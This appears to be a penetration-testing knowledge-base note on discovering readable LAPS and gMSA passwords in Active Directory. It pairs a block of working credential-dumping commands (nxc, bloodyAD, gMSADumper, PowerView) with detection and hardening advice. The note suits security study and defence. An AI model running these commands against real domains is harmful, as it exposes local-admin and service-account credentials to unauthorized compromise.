---
note_id: AD-1-04
title: "LAPS / gMSA readable-password discovery"
type: technique
phase: recon
mitre: [T1552]
impact_tier: standard
state_modifying: false
tools: [lapstoolkit, powerview]
canvas_node_id: 1fcf02b63f34
tags: [active-directory, technique, phase/recon, mitre/T1552]
aliases: ["LAPS / gMSA readable-password discovery"]
---

# LAPS / gMSA readable-password discovery

**MITRE:** `T1552`  |  **Phase:** `recon`  |  **Tools:** `lapstoolkit`, `powerview`
> **Detection:** LDAP reads of ms-Mcs-AdmPwd or msDS-ManagedPassword.

---

### Affected object / attribute
**`ms-Mcs-AdmPwd` / `msLAPS-Password`** (LAPS) and **`msDS-ManagedPassword`** (gMSA).

### Concept (deep)
LAPS stores per-host local admin passwords in AD; gMSA stores a managed password blob. Read access to either = **host admin** or **service-account compromise**.

### Exhaustive commands
```bash
# ── LAPS read ────────────────────────────────────────────────────────
nxc ldap dc.corp.local -u lowpriv -p 'Password123!' -M laps
bloodyAD -d corp.local -u lowpriv -p 'Password123!' \
  get object 'CN=WS01,CN=Computers,DC=corp,DC=local' --attr ms-Mcs-AdmPwd

# ── gMSA read ────────────────────────────────────────────────────────
nxc ldap dc.corp.local -u lowpriv -p 'Password123!' --gmsa
python3 gMSADumper.py -u lowpriv -p 'Password123!' -d corp.local

# ── PowerView ACL check ─────────────────────────────────────────────
Get-DomainObjectAcl -LDAPFilter '(ms-mcs-AdmPwdExpirationTime=*)' -ResolveGUIDs
```

### Detection
**4662** reads of `ms-Mcs-AdmPwd`/`msDS-ManagedPassword`; delegate LAPS read to a narrow group; use Windows LAPS encryption.

---

## Connections
- **Parent MOC:** [[01 - Reconnaissance & Enumeration]]
- **Upstream / Prerequisites:** [[LDAP - ADSI enumeration]] *(readable attrs)*
- **Downstream / Next Steps:** [[M1 - Target Attack Map]] *(cleartext creds)*
- **Tools Used:** [[LAPSToolkit]], [[PowerSploit]]
- **Visual Map:** [[AD.canvas]]
